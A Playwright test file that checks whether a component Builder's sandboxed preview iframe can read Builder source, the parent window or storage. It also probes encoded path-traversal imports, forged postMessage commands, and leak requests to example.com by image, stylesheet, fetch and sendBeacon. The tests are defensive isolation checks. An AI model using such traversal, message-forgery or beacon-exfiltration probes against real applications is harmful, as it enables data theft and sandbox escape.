// The preview runs project code: what it can and can't reach (plan/decisions/0001, decision 5).
// Each probe runs inside the preview's own frame, as a component's script would.
import { expect, test } from '@playwright/test';
import { openBuilder, openComponent, previewReady } from './helpers.js';

const previewFrame = (page) => page.frames().find((frame) => frame !== page.mainFrame() && frame.url() === 'about:srcdoc');

test('the preview can\'t read the Builder, its files or its window', async ({ page, baseURL }) => {
  await openBuilder(page);
  await openComponent(page, 'status-badge');
  const frame = previewFrame(page);
  const results = await frame.evaluate(async (origin) => {
    const attempt = async (probe) => {
      try {
        await probe();
        return 'reached';
      } catch (error) {
        return 'blocked';
      }
    };
    return {
      origin: self.origin,
      fetchSource: await attempt(() => fetch(`${origin}/src/app/main.js`)),
      importSource: await attempt(() => import(`${origin}/src/app/main.js`)),
      importFs: await attempt(() => import(`${origin}/@fs/${location.pathname}`)),
      importTraversal: await attempt(() => import(`${origin}/__preview/vendor/%2e%2e/%2e%2e/package.json`)),
      fetchElsewhere: await attempt(() => fetch('https://example.com/')),
      parentDocument: await attempt(async () => parent.document.title),
      parentBuilder: await attempt(async () => { if (!parent.zubraBuilder) throw new Error('none'); }),
      storage: await attempt(async () => localStorage.length),
      runtime: await attempt(() => import(`${origin}/__preview/runtime/index.js`)),
    };
  }, baseURL);
  expect(results).toEqual({
    origin: 'null',
    fetchSource: 'blocked',
    importSource: 'blocked',
    importFs: 'blocked',
    importTraversal: 'blocked',
    fetchElsewhere: 'blocked',
    parentDocument: 'blocked',
    parentBuilder: 'blocked',
    storage: 'blocked',
    runtime: 'reached', // what it may load: the Builder's /__preview/ files (runtime, theme, vendor)
  });
});

test('a forged selection names nothing the Builder doesn\'t have', async ({ page }) => {
  await openBuilder(page);
  await openComponent(page, 'status-badge');
  await expect(page.locator('#selected')).toHaveText('<status-badge>');
  const frame = previewFrame(page);
  // Not on the preview's channel, then on it but pointing at no element: both ignored.
  await frame.evaluate(() => {
    parent.postMessage({ zb: 'select', chain: ['0:1'], channel: 'guess' }, '*');
    const channel = document.querySelector('script:not([type])').textContent.match(/"channel":"([^"]+)"/)[1];
    parent.postMessage({ zb: 'select', chain: ['0:999999', 'x', { toString: null }], channel }, '*');
  });
  await page.waitForTimeout(300);
  await expect(page.locator('#selected')).toHaveText('<status-badge>');
});

// (Not covered, and not coverable from the page: the preview navigating itself away. See
// plan/decisions/0001, decision 5, and plan/open-questions.md Q9.)
test('nothing the preview loads reaches another server, not even an image or a style', async ({ page }) => {
  // What gets past the preview's Content Security Policy reaches the network, here this route.
  // (A request the policy blocks is reported to Playwright too, but fails with `csp`.)
  const requests = [];
  await page.route('https://example.com/**', (route) => { requests.push(route.request().url()); return route.fulfill({ status: 204, body: '' }); });
  await openBuilder(page);
  await openComponent(page, 'status-badge');
  await previewFrame(page).evaluate(async () => {
    new Image().src = 'https://example.com/leak.png?from=img';
    const link = Object.assign(document.createElement('link'), { rel: 'stylesheet', href: 'https://example.com/leak.css' });
    document.head.append(link);
    document.body.append(Object.assign(document.createElement('div'), { style: 'background:url(https://example.com/leak-bg.png)' }));
    try { await fetch('https://example.com/leak?from=fetch'); } catch {}
    navigator.sendBeacon?.('https://example.com/leak?from=beacon', 'x');
    await new Promise((resolve) => setTimeout(resolve, 500));
  });
  expect(requests).toEqual([]);
});

test('the preview can\'t undo or redo the Builder\'s edits', async ({ page }) => {
  await openBuilder(page);
  await openComponent(page, 'status-badge');
  await page.locator('#props [data-prop=variant] select').selectOption('danger');
  await expect.poll(async () => (await page.evaluate(() => window.zubraBuilder.state())).text).toContain('variant="danger"');
  await expect(page.locator('#preview[data-ready]')).toBeAttached();
  // Project code posts what a forwarded Ctrl+Z once looked like, on the preview's own channel.
  await previewFrame(page).evaluate(() => {
    const channel = document.querySelector('script:not([type])').textContent.match(/"channel":"([^"]+)"/)[1];
    for (const direction of ['undo', 'undo', 'redo']) parent.postMessage({ zb: 'history', direction, channel }, '*');
  });
  await page.waitForTimeout(800);
  const state = await page.evaluate(() => window.zubraBuilder.state());
  expect(state.text).toContain('variant="danger"');
  expect(state.canUndo).toBe(true);
  await expect(page.locator('#status')).not.toContainText('Undid');
});

test('a preview that navigates away is no longer listened to', async ({ page }) => {
  await openBuilder(page);
  await openComponent(page, 'status-badge');
  await previewFrame(page).evaluate(() => { location.href = 'about:blank'; });
  await expect(page.locator('#status')).toContainText('stopped listening');
  await expect(page.locator('#preview[data-ready]')).toHaveCount(0);
});

test('selection is shown inside a shadow-DOM component', async ({ page }) => {
  await openBuilder(page);
  await openComponent(page, 'flip-card');
  const preview = await previewReady(page);
  await preview.locator('flip-card [data-zb-at]').first().click({ force: true });
  await expect(page.locator('#selected')).not.toHaveText('<flip-card>');
  const shown = await previewFrame(page).evaluate(() => ({
    marked: document.querySelector('flip-card').shadowRoot.querySelectorAll('[data-zb-selected]').length,
    box: document.querySelector('[data-zb-box]')?.getBoundingClientRect().width ?? 0,
  }));
  expect(shown.marked).toBe(1);
  expect(shown.box).toBeGreaterThan(0);
});
